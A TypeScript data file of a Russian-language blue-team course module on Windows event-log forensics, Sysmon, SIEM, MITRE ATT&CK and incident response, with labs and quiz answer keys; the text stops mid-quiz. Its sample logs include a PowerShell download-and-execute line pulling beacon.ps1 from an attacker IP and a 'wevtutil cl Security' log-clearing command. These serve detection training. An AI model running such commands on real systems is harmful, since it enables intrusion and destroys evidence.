import type { CurriculumModule } from '../types';

export const MODULE_15_DATA: CurriculumModule = {
  moduleId: 'mod_15_dfir_siem_event_logs_and_mitre_attack',
  moduleNumber: 15,
  track: 'blue',
  sectorId: 2,
  title: 'Форензика (DFIR), Windows Event Logs, SIEM и матрица MITRE ATT&CK',
  subtitle: 'Security/Sysmon Event IDs (4624, 4625, 4688, Sysmon 1/10, 4104, 1102), Cyber Kill Chain, MITRE ATT&CK, Pyramid of Pain, NIST IR и APT-реконструкция',
  estimatedMinutes: 80,
  examXp: 550,
  completionMessage: 'МОДУЛЬ 15 ЗАВЕРШЕН! Ты покорил вершину Сектора 2 — цифровой криминалистический анализ и отражение APT-вторжений: от чтения Event Logs и телеметрии Sysmon до тактик матрицы MITRE ATT&CK и фаз Incident Response!',
  lessons: [
    {
      lessonId: 'les_15_1',
      title: '15.1. Криминалистика Windows Event Logs и телеметрия Sysmon',
      screens: [
        {
          screenId: '15_1_s1',
          title: 'Журналы аудита Windows Security и ключевые Event ID',
          content: 'Журнал событий Windows (`%SystemRoot%\\System32\\Winevt\\Logs\\Security.evtx`) фиксирует факты аутентификации, изменения прав и исполнения процессов. При форензике аналитики опираются на стандартизированные идентификаторы событий (Event ID).',
          bullets: [
            '**Event ID 4624 (Успешный вход):** Содержит поле `Logon Type`: Type 2 (Interactive — клавиатурный вход за консолью), Type 3 (Network — доступ по сети через SMB/RPC, признак Pass-the-Hash), Type 10 (RemoteInteractive — подключение по RDP).',
            '**Event ID 4625 (Неудачный вход):** Фиксирует попытку входа с неверным паролем, имя пользователя и IP источника (признак Password Spraying или Brute-Force).',
            '**Event ID 4688 (Создание процесса):** Фиксирует запуск исполняемых файлов. При включенной политике аудита содержит полную командную строку `CommandLine` и ParentProcessName.',
            '**Event ID 4697 / 7045 (Установка службы):** Регистрация нового сервиса в системе (популярный механизм закрепления Persistence).',
            '**Event ID 1102 (The audit log was cleared):** Очистка журнала безопасности утилитой `wevtutil cl Security` (признак Defense Evasion).'
          ]
        },
        {
          screenId: '15_1_s2',
          title: 'Расширенная телеметрия Microsoft Sysmon и ScriptBlock Logging',
          content: 'Диспетчер системного мониторинга Sysmon предоставляет непрерывный поток низкоуровневых событий хоста, регистрируемых на уровне драйвера ядра.',
          bullets: [
            '**Sysmon Event ID 1 (Process Creation):** Глубокая запись запуска процессов с хэшами SHA256/MD5 бинарника, родителем и текущим каталогом.',
            '**Sysmon Event ID 3 (Network Connection):** Фиксирует установление сетевых соединений процессами (IP-адреса, порты, протоколы).',
            '**Sysmon Event ID 10 (ProcessAccess):** Отслеживает открытие дескрипторов одного процесса другим. Обращение процесса powershell.exe к памяти lsass.exe с маской доступа `GrantedAccess 0x1010` (PROCESS_VM_READ) — прямая сигнатура выгрузки хэшей Mimikatz.',
            '**PowerShell Event ID 4104 (ScriptBlock Logging):** Журналирует полный исходный текст выполненных блоков кода PowerShell, включая распакованные из base64 команды.'
          ]
        }
      ],
      interactive: {
        type: 'log_inspector',
        title: 'Лаба 15.1: Расследование инцидентов по Windows Event Logs и Sysmon',
        cases: [
          {
            caseId: 'm15_log_1',
            title: 'Кейс 1: Детект доступа к памяти процесса LSASS (Sysmon Event ID 10)',
            briefing: 'Изучите событие Sysmon Event 10. Найдите строку, указывающую на процесс-мишень хранения учетных данных.',
            affinityTag: 'blue',
            artifactName: 'sysmon_event_10_lsass.log',
            lines: [
              'LogName: Microsoft-Windows-Sysmon/Operational',
              'EventID: 10 (ProcessAccess)',
              'SourceImage: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
              'SourceProcessId: 4892',
              'TargetImage: C:\\Windows\\System32\\lsass.exe',
              'GrantedAccess: 0x1010',
              'CallTrace: C:\\Windows\\SYSTEM32\\ntdll.dll+9d414|C:\\Windows\\System32\\KERNELBASE.dll+2c35e'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 указывает, что целевым процессом манипуляции являлся C:\\Windows\\System32\\lsass.exe. В сочетании с GrantedAccess 0x1010 это классический признак извлечения NTLM-хэшей из ОЗУ.'
          },
          {
            caseId: 'm15_log_2',
            title: 'Кейс 2: Анализ сетевого входа Pass-the-Hash (Security Event ID 4624)',
            briefing: 'Проанализируйте событие успешного входа 4624. Выделите строку с типом входа, характерным для сетевого подключения по протоколу SMB.',
            affinityTag: 'blue',
            artifactName: 'event_4624_network_logon.log',
            lines: [
              'EventID: 4624 (An account was successfully logged on)',
              'SubjectUserSid: S-1-0-0',
              'TargetUserName: Administrator',
              'TargetDomainName: CORP',
              'LogonType: 3',
              'LogonProcessName: NtLmSsp',
              'AuthenticationPackageName: NTLM',
              'WorkstationName: KALI-ATTACKER',
              'SourceNetworkAddress: 10.10.14.5'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 содержит LogonType: 3 (Network Logon). Вход с удаленного IP по протоколу NTLM от имени Administrator без предварительного ввода пароля подтверждает атаку Pass-the-Hash.'
          },
          {
            caseId: 'm15_log_3',
            title: 'Кейс 3: Обнаружение вредоносного ScriptBlock PowerShell (Event ID 4104)',
            briefing: 'Изучите дамп ScriptBlock Logging. Выделите строку кода полезной нагрузки, выполняющую загрузку внешнего скрипта в память.',
            affinityTag: 'blue',
            artifactName: 'event_4104_powershell_iex.log',
            lines: [
              'EventID: 4104 (Execute a Remote Command / ScriptBlock)',
              'MessageNumber: 1',
              'ScriptBlockText:',
              'function Invoke-Recon {',
              '    IEX (New-Object Net.WebClient).DownloadString("http://10.10.14.5/beacon.ps1")',
              '}',
              'Invoke-Recon'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 содержит вызов IEX (New-Object Net.WebClient).DownloadString, скачивающий пейлоад beacon.ps1 прямо в оперативную память процесса.'
          },
          {
            caseId: 'm15_log_4',
            title: 'Кейс 4: Фиксация факта очистки журнала аудита безопасности (Event ID 1102)',
            briefing: 'Анализ журнала событий безопасности. Выделите процесс, инициализировавший уничтожение журналов аудита.',
            affinityTag: 'blue',
            artifactName: 'event_1102_log_cleared.log',
            lines: [
              'EventID: 1102 (The audit log was cleared)',
              'SubjectUserSid: S-1-5-21-397955417-626991123-2654080886-500',
              'SubjectUserName: Administrator',
              'SubjectDomainName: CORP-DC',
              'ProcessName: C:\\Windows\\System32\\wevtutil.exe',
              'CommandLine: wevtutil cl Security'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 регистрирует запуск утилиты C:\\Windows\\System32\\wevtutil.exe. Это прямое свидетельство тактики Defense Evasion (техника T1070.001 по матрице MITRE ATT&CK).'
          }
        ]
      }
    },
    {
      lessonId: 'les_15_2',
      title: '15.2. Модели угроз: Cyber Kill Chain, матрица MITRE ATT&CK и Пирамида боли',
      screens: [
        {
          screenId: '15_2_s1',
          title: 'Моделирование атак: Cyber Kill Chain и таксономия MITRE ATT&CK',
          content: 'Для стандартизации описания угроз и построения эшелонированной обороны индустрия информационной безопасности использует унифицированные модели.',
          bullets: [
            '**Lockheed Martin Cyber Kill Chain (7 фаз):** Reconnaissance -> Weaponization -> Delivery -> Exploitation -> Installation -> Command and Control (C2) -> Actions on Objectives. Разрыв цепочки на любой фазе срывает атаку.',
            '**Матрица MITRE ATT&CK:** База знаний о реальных действиях злоумышленников, сгруппированная по 14 тактикам (целям атаки): Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, C2, Exfiltration, Impact.',
            '**Ключевые техники ATT&CK:** T1566 (Phishing), T1059.001 (PowerShell), T1548.002 (Bypass UAC), T1003.001 (LSASS Memory), T1550.002 (Pass the Hash), T1070.001 (Clear Windows Event Logs).'
          ]
        },
        {
          screenId: '15_2_s2',
          title: 'Пирамида боли Дэвида Бьянко (Pyramid of Pain)',
          content: 'Пирамида боли иллюстрирует, сколько усилий требуется приложить злоумышленнику для адаптации своего инструментария, когда защитники блокируют конкретный тип индикаторов.',
          bullets: [
            '**Hash Values (Trivial):** Изменение одного байта в файле меняет хэш MD5/SHA256, обходя сигнатурную блокировку.',
            '**IP Addresses (Easy):** Атакующий переключается на новый прокси-сервер или арендует новый VPS.',
            '**Domain Names (Simple):** Смена доменного имени или использование алгоритмов генерации доменов (DGA).',
            '**Network & Host Artifacts (Annoying):** Смена User-Agent браузера, ключа реестра или порта листенера заставляет атакующего вносить правки в код.',
            '**Tools (Challenging):** Блокировка утилит (Mimikatz, SharpHound) требует от противника разработки собственных программных аналогов.',
            '**TTPs (Tough):** Изменение тактик, техник и процедур (TTPs) заставляет атакующего полностью переучивать операторов и менять всю архитектуру нападения.'
          ]
        }
      ],
      interactive: {
        type: 'role_matcher',
        title: 'Лаба 15.2: Сопоставление индикаторов и техник по MITRE ATT&CK и Pyramid of Pain',
        optionsPool: [
          'T1003.001 (LSASS Memory)',
          'T1070.001 (Clear Event Logs)',
          'T1550.002 (Pass the Hash)',
          'TTPs (Tough to Change)',
          'Hash Values (Trivial)',
          'T1059.001 (PowerShell)'
        ],
        cases: [
          {
            caseId: 'm15_rm_1',
            scenario: 'Злоумышленник выполняет дамп учетных данных из оперативной памяти процесса lsass.exe с помощью Mimikatz.',
            correctAnswer: 'T1003.001 (LSASS Memory)',
            explanation: 'Техника T1003.001 (OS Credential Dumping: LSASS Memory) описывает извлечение секретов из памяти LSA.'
          },
          {
            caseId: 'm15_rm_2',
            scenario: 'Оператор Red Team выполняет команду wevtutil cl Security для сокрытия следов пребывания в системе.',
            correctAnswer: 'T1070.001 (Clear Event Logs)',
            explanation: 'Техника T1070.001 (Indicator Removal: Clear Windows Event Logs) относится к тактике Defense Evasion.'
          },
          {
            caseId: 'm15_rm_3',
            scenario: 'Атакующий аутентифицируется на удаленном хосте по протоколу SMB с использованием ранее извлеченного NTLM-хэша без ввода пароля.',
            correctAnswer: 'T1550.002 (Pass the Hash)',
            explanation: 'Техника T1550.002 (Use Alternate Authentication Material: Pass the Hash) описывает горизонтальное перемещение по хэшам.'
          },
          {
            caseId: 'm15_rm_4',
            scenario: 'Защитники выявили паттерн поведения атакующего: вызов CreateRemoteThread для инъекции шелл-кода и изменили правила EDR. Атакующему приходится переделывать всю стратегию.',
            correctAnswer: 'TTPs (Tough to Change)',
            explanation: 'Вершина пирамиды боли — TTPs (Tactics, Techniques and Procedures). Блокировка TTP наносит максимальный ущерб операциям противника.'
          },
          {
            caseId: 'm15_rm_5',
            scenario: 'Антивирус заблокировал бинарник по хэшу SHA-256. Атакующий добавил в конец файла пустой комментарий и перекомпилировал софт.',
            correctAnswer: 'Hash Values (Trivial)',
            explanation: 'Хэши файлов находятся в самом низу пирамиды боли, так как их смена тривиальна для злоумышленника.'
          },
          {
            caseId: 'm15_rm_6',
            scenario: 'Запуск вредоносного скрипта через powershell.exe с флагом -EncodedCommand.',
            correctAnswer: 'T1059.001 (PowerShell)',
            explanation: 'Техника T1059.001 (Command and Scripting Interpreter: PowerShell) описывает исполнение кода в среде PowerShell.'
          }
        ]
      }
    },
    {
      lessonId: 'les_15_3',
      title: '15.3. Архитектура SIEM и жизненный цикл Incident Response (NIST SP 800-61)',
      screens: [
        {
          screenId: '15_3_s1',
          title: 'Системы SIEM: агрегация, нормализация и правила корреляции',
          content: 'SIEM (Security Information and Event Management) — центральный аналитический хаб современного Центра мониторинга кибербезопасности (SOC).',
          bullets: [
            '**Сбор и пересылка телеметрии:** Агенты и сенсоры (Winlogbeat, Splunk Universal Forwarder, Syslog, а также корпоративные решения уровня **MaxPatrol SIEM**, **Kaspersky KATA/KES**, **BI.ZONE EDR**) передают логи серверов и конечных точек на обработчики.',
            '**Нормализация данных:** Приведение разнородных логов к единым стандартам полей (Elastic Common Schema ECS, CEF).',
            '**Правила корреляции и языки запросов:** Автоматизированные триггеры и поиск угроз на языках **KQL / SPL / Lucene / Sigma**, связывающие события во времени. Например: "Событие Sysmon 10 (доступ к LSASS) + Событие 4624 (сетевой вход от того же аккаунта в течение 5 минут) = Алерт Pass-the-Hash".',
            '**Метрики SOC:** MTTD (Mean Time to Detect) — среднее время обнаружения атаки; MTTR (Mean Time to Respond) — среднее время локализации.'
          ]
        },
        {
          screenId: '15_3_s2',
          title: 'Модели Incident Response: SANS PICERL, NIST SP 800-61 (r2 / Rev. 3) и золотое правило форензики',
          content: 'Классический **SANS PICERL** выделяет 6 операционных шагов, **NIST SP 800-61r2** объединяет их в 4 фазы (*Preparation*; *Detection & Analysis*; *Containment, Eradication & Recovery*; *Post-Incident Activity*), а современный **NIST SP 800-61 Rev. 3 (2025)** выстраивает реагирование по **6 функциям ядра NIST CSF 2.0** (*Govern, Identify, Protect, Detect, Respond, Recover*):',
          bullets: [
            '**1. Preparation (Подготовка):** Создание процедур и плейбуков, бэкапов и развертывание средств телеметрии (в NIST CSF 2.0 / 800-61r3 опирается на функции *Govern, Identify, Protect*).',
            '**2. Detection & Analysis / Identification (Обнаружение и анализ):** Триаж алертов, проверка на False Positive, сбор артефактов (IoC) — соответствует функции *Detect*.',
            '**3. Containment (Сдерживание / Изоляция):** Сетевая изоляция скомпрометированного узла (Network Quarantine, фаза *Respond*). **ЗОЛОТОЕ ПРАВИЛО:** Категорически запрещено выдергивать шнур питания из розетки! Обесточивание машины уничтожает энергозависимую оперативную память (ОЗУ), где находятся активные процессы малвари, распакованный/инжектированный код, C2-сессии и учётные данные (современные шифровальщики почти всегда сразу затирают сеансовые ключи в RAM, поэтому главная цель дампа — форензика цепочки атаки и IoC).',
            '**4. Eradication (Искоренение):** Удаление вредоносного софта, бэкдоров и сброс скомпрометированных паролей (часть объединённой фазы Containment, Eradication & Recovery в NIST SP 800-61r2).',
            '**5. Recovery (Восстановление):** Ввод систем в строй из доверенных резервных копий с повышенным уровнем мониторинга (функция *Recover*).',
            '**6. Post-Incident Activity / Lessons Learned (Уроки):** Разбор инцидента (Post-Mortem), обновление правил детекта (Sigma/SIEM) и укрепление защиты.'
          ]
        }
      ],
      mediaSpec: {
        durationSec: 50,
        visualDescription: 'Аналитики SOC обнаруживают запуск шифровальщика по аномалии массовой перезаписи файлов. Дежурный офицер IR активирует процедуру изоляции хоста через EDR, блокируя сетевой порт коммутатора без выключения питания машины. Форензик-эксперт снимает дамп ОЗУ для сохранения активных процессов малвари, инжектированного кода, C2-сессий и учётных данных — ключевых артефактов цепочки атаки.',
        voiceoverText: 'Главная ошибка новичков при атаке шифровальщика — выдернуть шнур питания из розетки. Это навсегда уничтожает энергозависимую память ОЗУ. Современные шифровальщики почти всегда сразу затирают сеансовые ключи в RAM, но именно в памяти остаются активные процессы малвари, распакованный код, C2-сессии и скомпрометированные учётные данные — без дампа ОЗУ невозможно восстановить полную цепочку атаки и собрать IoC.'
      },
      interactive: {
        type: 'vector_triage',
        title: 'Лаба 15.3: Триаж инцидента и принятие решений при реагировании (IR)',
        scenarios: [
          {
            scenarioId: 'm15_vt_1',
            title: 'Сценарий 1: Обнаружение активности шифровальщика на критическом файл-сервере',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'SIEM зафиксировала лавинообразное переименование файлов с расширением .locked процессом svchost_fake.exe. На экране выведено сообщение Ransomware.',
            options: [
              {
                optionId: 'opt_15_1_a',
                label: 'Изолировать сервер от сети программно через EDR / отключить сетевой кабель, сохранив питание, и немедленно снять полный дамп оперативной памяти ОЗУ',
                metricsBadge: 'Эффективность: 10/10 | Сохранение памяти: MAX | Соответствие NIST',
                isOptimal: true,
                consequenceLog: '[+] Сервер изолирован от сети. Дамп ОЗУ снят утилитой WinPmem: сохранены активные процессы малвари, инжектированный код, C2-сессии, учётные данные и IoC для форензики цепочки атаки.',
                explanation: 'Сетевая изоляция без отключения питания останавливает распространение по сети и сохраняет содержимое ОЗУ (активные процессы, инжектированный код, C2-сессии и учётные данные) для расследования.'
              },
              {
                optionId: 'opt_15_1_b',
                label: 'Немедленно выдернуть шнур электропитания из блока питания сервера',
                metricsBadge: 'Эффективность: 2/10 | Потеря данных: КРИТИЧЕСКАЯ | Нарушение стандарта',
                isOptimal: false,
                consequenceLog: '[-] Питание отключено. Данные ОЗУ стерты: активные процессы малвари, инжектированный код, C2-сессии и учётные данные безвозвратно утрачены, восстановить цепочку атаки невозможно.',
                explanation: 'Обесточивание хоста уничтожает энергозависимую память (RAM) и лишает форензик-экспертов критических артефактов (процессов малвари, C2-сессий, учётных данных и IoC).'
              }
            ]
          },
          {
            scenarioId: 'm15_vt_2',
            title: 'Сценарий 2: Получение криминалистического дампа оперативной памяти (Live Memory Acquisition)',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'На изолированном компьютере требуется зафиксировать артефакты присутствия бесфайлового импланта в ОЗУ.',
            options: [
              {
                optionId: 'opt_15_2_a',
                label: 'Подключить внешний криминалистический накопитель и запустить утилиту сбора дампа ОЗУ (WinPmem / FTK Imager CLI) с фиксацией хэша SHA-256 образа',
                metricsBadge: 'Эффективность: 10/10 | Целостность доказательств: MAX | Chain of Custody',
                isOptimal: true,
                consequenceLog: '[+] Снят полный дамп ОЗУ mem_dump.raw. Хэш SHA-256 задокументирован в криминалистическом протоколе.',
                explanation: 'Снятие дампа с расчетом хэша гарантирует неизменность доказательств в соответствии с требованиями Chain of Custody.'
              },
              {
                optionId: 'opt_15_2_b',
                label: 'Перезагрузить компьютер в безопасный режим (Safe Mode) для удобного копирования файлов',
                metricsBadge: 'Эффективность: 0/10 | Разрушение улик: ПОЛНОЕ | Провал экспертизы',
                isOptimal: false,
                consequenceLog: '[-] При перезагрузке все энергозависимые артефакты бесфайлового шелла были уничтожены.',
                explanation: 'Перезагрузка уничтожает оперативную память, в которой находился бесфайловый вредоносный процесс.'
              }
            ]
          },
          {
            scenarioId: 'm15_vt_3',
            title: 'Сценарий 3: Фаза искоренения вредоносного присутствия (Eradication)',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'Анализ выявил, что злоумышленники получили доступ через уязвимость Log4j, закрепились через службу с правами SYSTEM и скомпрометировали учетку Domain Admin.',
            options: [
              {
                optionId: 'opt_15_3_a',
                label: 'Закрыть уязвимость Log4j, удалить созданную службу, инициировать процедуру двойного сброса пароля krbtgt и всех административных учетных записей',
                metricsBadge: 'Эффективность: 10/10 | Полная зачистка: MAX | Исключение повторного входа',
                isOptimal: true,
                consequenceLog: '[+] Уязвимость устранена, бэкдор удален, билеты Kerberos аннулированы двойной сменой пароля krbtgt.',
                explanation: 'Искоренение требует устранения точки входа, удаления механизмов закрепления и сброса всех скомпрометированных доменных ключей.'
              },
              {
                optionId: 'opt_15_3_b',
                label: 'Только удалить исполняемый файл службы и перезапустить сервер',
                metricsBadge: 'Эффективность: 3/10 | Повторный взлом: ВЫСОКИЙ РИСК',
                isOptimal: false,
                consequenceLog: '[-] Злоумышленник повторно проник через незакрытую брешь Log4j и использовал валидный билет Golden Ticket.',
                explanation: 'Удаление одного файла без закрытия уязвимости и сброса krbtgt оставляет инфраструктуру открытой для повторного захвата.'
              }
            ]
          },
          {
            scenarioId: 'm15_vt_4',
            title: 'Сценарий 4: Подведение итогов инцидента (Post-Incident Lessons Learned)',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'Инцидент успешно ликвидирован. Руководство запрашивает комплексные меры по предотвращению подобных атак в будущем.',
            options: [
              {
                optionId: 'opt_15_4_a',
                label: 'Составить подробный отчет Post-Mortem, включить правила корреляции в SIEM на основе выявленных IoC/TTPs, внедрить сегментацию сети и LAPS',
                metricsBadge: 'Эффективность: 10/10 | Системное улучшение: MAX | NIST Compliance',
                isOptimal: true,
                consequenceLog: '[+] Отчет утвержден, правила SIEM внедрены, внедрение LAPS и сетевой сегментации завершено.',
                explanation: 'Фаза Lessons Learned трансформирует опыт расследования инцидента в системные меры укрепления инфраструктуры.'
              },
              {
                optionId: 'opt_15_4_b',
                label: 'Ограничиться устным докладом о том, что все вирусы успешно удалены',
                metricsBadge: 'Эффективность: 1/10 | Риск повторения: КРИТИЧЕСКИЙ',
                isOptimal: false,
                consequenceLog: '[-] Системные недостатки архитектуры не были исправлены, аналогичная атака повторилась через 2 месяца.',
                explanation: 'Отсутствие фиксации уроков инцидента гарантирует повторение аналогичных вторжений.'
              }
            ]
          }
        ]
      }
    },
    {
      lessonId: 'les_15_4',
      title: '15.4. Реконструкция сложного вторжения (Attack Chain Reconstruction)',
      screens: [
        {
          screenId: '15_4_s1',
          title: 'Сквозная хронология APT-атаки: от фишинга до кражи секретов',
          content: 'Реальные APT-группировки используют многоступенчатые цепочки (Attack Chains). Задачей криминалиста является выстраивание единого таймлайна инцидента из разрозненных фрагментов логов.',
          bullets: [
            '**Этап 1: Доставка и исполнение:** Документ Word с макросом порождает процесс PowerShell с закодированной командой (Sysmon Event ID 1).',
            '**Этап 2: Доступ к учетным данным:** Выполнение скрипта сбора паролей, доступ к памяти LSASS (Sysmon Event ID 10).',
            '**Этап 3: Горизонтальное перемещение:** Вход по сети через Pass-the-Hash на контроллер домена (Security Event ID 4624 Logon Type 3).',
            '**Этап 4: Заметание следов:** Очистка журнала безопасности утилитой wevtutil (Security Event ID 1102).'
          ]
        },
        {
          screenId: '15_4_s2',
          title: 'Корреляция межхостовых событий и подготовка к Босс-Рейду',
          content: 'Сопоставление временных меток (Timestamps) и идентификаторов сессий (Logon GUID) позволяет отследить весь путь атакующего через сеть предприятия.',
          bullets: [
            '**Анализ родительских процессов:** В нормальной системе процесс офисного пакета (WINWORD.EXE) никогда не должен порождать командный интерпретатор (cmd.exe, powershell.exe).',
            '**Временная корреляция:** Разрыв во времени между дампом LSASS и сетевым входом на контроллер домена обычно составляет считанные минуты.',
            '**Связывание IoC:** Единая картина инцидента документируется с привязкой к матрице MITRE ATT&CK для передачи руководству и правоохранительным органам.'
          ]
        }
      ],
      interactive: {
        type: 'log_inspector',
        title: 'Лаба 15.4: Сквозное расследование APT-цепочки вторжения',
        cases: [
          {
            caseId: 'm15_apt_1',
            title: 'Кейс 1: Первичное исполнение через офисный макрос (Sysmon Event ID 1)',
            briefing: 'Изучите событие создания процесса. Выделите строку с подозрительным родительским процессом офисного приложения.',
            affinityTag: 'blue',
            artifactName: 'apt_step1_execution.log',
            lines: [
              'LogName: Microsoft-Windows-Sysmon/Operational',
              'EventID: 1 (Process Create)',
              'Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
              'CommandLine: powershell.exe -ExecutionPolicy Bypass -NoProfile -enc SQBFAFgA...',
              'ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE',
              'ParentCommandLine: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "invoice.docm"',
              'User: CORP\\accountant'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 фиксирует, что родительским процессом для powershell.exe выступил WINWORD.EXE. Это аномалия Parent-Child, однозначно указывающая на исполнение вредоносного макроса.'
          },
          {
            caseId: 'm15_apt_2',
            title: 'Кейс 2: Выгрузка паролей из процесса LSASS (Sysmon Event ID 10)',
            briefing: 'Анализ доступа к ОЗУ. Найдите строку, подтверждающую чтение виртуальной памяти процесса учетных записей.',
            affinityTag: 'blue',
            artifactName: 'apt_step2_credential_access.log',
            lines: [
              'LogName: Microsoft-Windows-Sysmon/Operational',
              'EventID: 10 (ProcessAccess)',
              'SourceImage: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
              'TargetImage: C:\\Windows\\System32\\lsass.exe',
              'GrantedAccess: 0x1010',
              'CallTrace: C:\\Windows\\SYSTEM32\\ntdll.dll+9d414|C:\\Windows\\System32\\KERNELBASE.dll+2c35e',
              'User: CORP\\accountant'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 указывает GrantedAccess: 0x1010 (PROCESS_VM_READ). Процесс PowerShell прочитал память lsass.exe для извлечения NTLM-хэша администратора.'
          },
          {
            caseId: 'm15_apt_3',
            title: 'Кейс 3: Латеральное перемещение на контроллер домена (Event ID 4624)',
            briefing: 'Журнал Security на контроллере домена. Выделите IP-адрес зараженного компьютера бухгалтерии, с которого выполнен вход.',
            affinityTag: 'blue',
            artifactName: 'apt_step3_lateral_movement.log',
            lines: [
              'EventID: 4624 (Logon)',
              'TargetUserName: Administrator',
              'TargetDomainName: CORP',
              'LogonType: 3',
              'AuthenticationPackageName: NTLM',
              'WorkstationName: WS-ACC-01',
              'IpAddress: 10.10.10.42'
            ],
            targetLineIndex: 6,
            explanation: 'Строка 07 содержит IpAddress: 10.10.10.42 (рабочая станция бухгалтера WS-ACC-01). Скомпрометированный NTLM-хэш использован для входа на DC по типу Logon Type 3.'
          },
          {
            caseId: 'm15_apt_4',
            title: 'Кейс 4: Заметание следов утилитой wevtutil (Event ID 1102)',
            briefing: 'Журнал аудита контроллера домена. Выделите команду очистки журнала событий безопасности.',
            affinityTag: 'blue',
            artifactName: 'apt_step4_anti_forensics.log',
            lines: [
              'EventID: 1102 (The audit log was cleared)',
              'SubjectUserName: Administrator',
              'SubjectDomainName: CORP',
              'ProcessName: C:\\Windows\\System32\\wevtutil.exe',
              'CommandLine: wevtutil cl Security',
              'Activity: Defense Evasion'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 фиксирует исполнение команды wevtutil cl Security. Атакующий уничтожил журнал аудита перед завершением вторжения.'
          }
        ]
      }
    }
  ],
  quiz: [
    {
      id: 'q15_1',
      question: 'Какой тип входа (Logon Type) в Security Event ID 4624 характерен для сетевой аутентификации по SMB/RPC при атаке Pass-the-Hash?',
      options: [
        'Logon Type 3 (Network)',
        'Logon Type 2 (Interactive)',
        'Logon Type 10 (RemoteInteractive)',
        'Logon Type 5 (Service)'
      ],
      correctIndex: 0,
      explanation: 'Logon Type 3 обозначает сетевой вход без создания интерактивного рабочего стола, используемый протоколами SMB, RPC и Pass-the-Hash.',
      topicTags: ['windows-event-logs', 'logon-types', 'pass-the-hash']
    },
    {
      id: 'q15_2',
      question: 'Какой Event ID в журнале безопасности Windows фиксирует факт очистки журнала аудита безопасности утилитой wevtutil?',
      options: ['Event ID 1102', 'Event ID 4624', 'Event ID 4688', 'Event ID 7045'],
      correctIndex: 0,
      explanation: 'Event ID 1102 ("The audit log was cleared") генерируется системой при любой попытке очистки журнала Security.',
      topicTags: ['windows-event-logs', 'anti-forensics', 'wevtutil']
    },
    {
      id: 'q15_3',
      question: 'Какое событие в журнале Sysmon (System Monitor) фиксирует факт создания нового процесса с записью полной командной строки и хэша файла?',
      options: ['Event ID 1', 'Event ID 3', 'Event ID 10', 'Event ID 11'],
      correctIndex: 0,
      explanation: 'Sysmon Event ID 1 регистрирует запуск процессов с подробными атрибутами (CommandLine, Hashes, ParentImage).',
      topicTags: ['sysmon', 'process-creation', 'dfir']
    },
    {
      id: 'q15_4',
      question: 'Какое событие Sysmon отслеживает открытие дескриптора и доступ одного процесса к оперативной памяти другого (ProcessAccess)?',
      options: ['Event ID 10', 'Event ID 7', 'Event ID 3', 'Event ID 8'],
      correctIndex: 0,
      explanation: 'Sysmon Event ID 10 фиксирует межпроцессный доступ, включая чтение памяти LSASS для дампа хэшей.',
      topicTags: ['sysmon', 'lsass', 'process-access']
    },
    {
      id: 'q15_5',
      question: 'Какой идентификатор события PowerShell регистрирует полное деобфусцированное содержимое исполняемых скриптов (ScriptBlock Logging)?',
      options: ['Event ID 4104', 'Event ID 4624', 'Event ID 7045', 'Event ID 1000'],
      correctIndex: 0,
      explanation: 'Event ID 4104 в журнале Microsoft-Windows-PowerShell/Operational содержит полный текст выполненного блока кода.',
      topicTags: ['powershell', 'scriptblock-logging', 'dfir']
    },
    {
      id: 'q15_6',
      question: 'Какая фаза является первой в классической модели Lockheed Martin Cyber Kill Chain?',
      options: ['Reconnaissance (Разведка)', 'Weaponization (Вооружение)', 'Delivery (Доставка)', 'Exploitation (Эксплуатация)'],
      correctIndex: 0,
      explanation: 'Cyber Kill Chain начинается с фазы разведки (Reconnaissance) для сбора сведений о цели.',
      topicTags: ['cyber-kill-chain', 'threat-modeling']
    },
    {
      id: 'q15_7',
      question: 'К какой тактике по матрице MITRE ATT&CK относится техника T1070.001 (Clear Windows Event Logs)?',
      options: [
        'Defense Evasion (Сокрытие действий)',
        'Initial Access (Первичный доступ)',
        'Credential Access (Доступ к учетным данным)',
        'Exfiltration (Эксфильтрация данных)'
      ],
      correctIndex: 0,
      explanation: 'Очистка журналов событий направлена на заметание следов и классифицируется как тактика Defense Evasion.',
      topicTags: ['mitre-attack', 'defense-evasion']
    },
    {
      id: 'q15_8',
      question: 'Какой уровень Пирамиды боли Дэвида Бьянко (Pyramid of Pain) является самым сложным и дорогостоящим для изменения злоумышленником при блокировке защитниками?',
      options: [
        'TTPs (Tactics, Techniques & Procedures)',
        'Tools (Инструменты)',
        'IP Addresses (IP-адреса)',
        'Hash Values (Хэши файлов)'
      ],
      correctIndex: 0,
      explanation: 'Блокировка TTPs на вершине пирамиды заставляет противника полностью менять образ действий и алгоритмы атак.',
      topicTags: ['pyramid-of-pain', 'threat-intelligence', 'ttps']
    },
    {
      id: 'q15_9',
      question: 'Почему при реагировании на атаку программы-вымогателя (Ransomware) категорически запрещено немедленно выключать электропитание компьютера из розетки?',
      options: [
        'Обесточивание уничтожает энергозависимую оперативную память (ОЗУ), где находятся активные процессы малвари, распакованный/инжектированный код, C2-сессии и учётные данные',
        'Выключение питания повреждает кабель витой пары',
        'Выключение питания автоматически форматирует жесткий диск',
        'Компьютер невозможно будет включить повторно'
      ],
      correctIndex: 0,
      explanation: 'Отключение питания без снятия дампа ОЗУ безвозвратно стирает активные процессы малвари, распакованный код, C2-сессии и учётные данные; современные шифровальщики почти всегда сразу затирают сеансовые ключи в RAM, поэтому главная ценность дампа — форензика цепочки атаки и IoC.',
      topicTags: ['dfir', 'incident-response', 'memory-forensics']
    },
    {
